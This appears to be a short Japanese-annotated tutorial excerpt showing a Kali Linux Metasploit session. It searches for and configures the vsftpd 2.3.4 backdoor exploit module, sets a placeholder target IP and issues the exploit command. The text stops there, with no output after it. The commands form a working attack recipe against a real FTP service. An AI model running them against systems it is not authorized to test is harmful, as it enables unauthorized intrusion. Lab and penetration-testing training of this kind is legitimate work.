
## Kali Linux

```
// Metasploit Framework起動
root@kali:~# msfconsole

[-] ***rting the Metasploit Framework console...-
[-] * WARNING: No database support: No database YAML file
[-] ***
                                                  
IIIIII    dTb.dTb        _.---._
  II     4'  v  'B   .'"".'/|\`.""'.
  II     6.     .P  :  .' / | \ `.  :
  II     'T;. .;P'  '.'  /  |  \  `.'
  II      'T; ;P'    `. /   |   \ .'
IIIIII     'YvP'       `-.__|__.-'

I love shells --egypt


       =[ metasploit v5.0.41-dev                          ]
+ -- --=[ 1914 exploits - 1074 auxiliary - 330 post       ]
+ -- --=[ 556 payloads - 45 encoders - 10 nops            ]
+ -- --=[ 4 evasion                                       ]

msf5 > 

// searchコマンドでポート2１（vsftpd）に使用できるMetasploitモジュールを検索
msf5 > search vsftpd

Matching Modules
================

   #  Name                                  Disclosure Date  Rank       Check  Description
   -  ----                                  ---------------  ----       -----  -----------
   0  exploit/unix/ftp/vsftpd_234_backdoor  2011-07-03       excellent  No     VSFTPD v2.3.4 Backdoor Command Execution

// 使用するモジュールを指定
msf5 > use exploit/unix/ftp/vsftpd_234_backdoor

// オプションを確認
msf5 exploit(unix/ftp/vsftpd_234_backdoor) > show options

odule options (exploit/unix/ftp/vsftpd_234_backdoor):

   Name    Current Setting  Required  Description
   ----    ---------------  --------  -----------
   RHOSTS                   yes       The target address range or CIDR identifier
   RPORT   21               yes       The target port (TCP)


Exploit target:

   Id  Name
   --  ----
   0   Automatic

// 対象IPを指定
msf5 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOST [対象IP]

// exploi実行
msf5 exploit(unix/ftp/vsftpd_234_backdoor) > exploit
```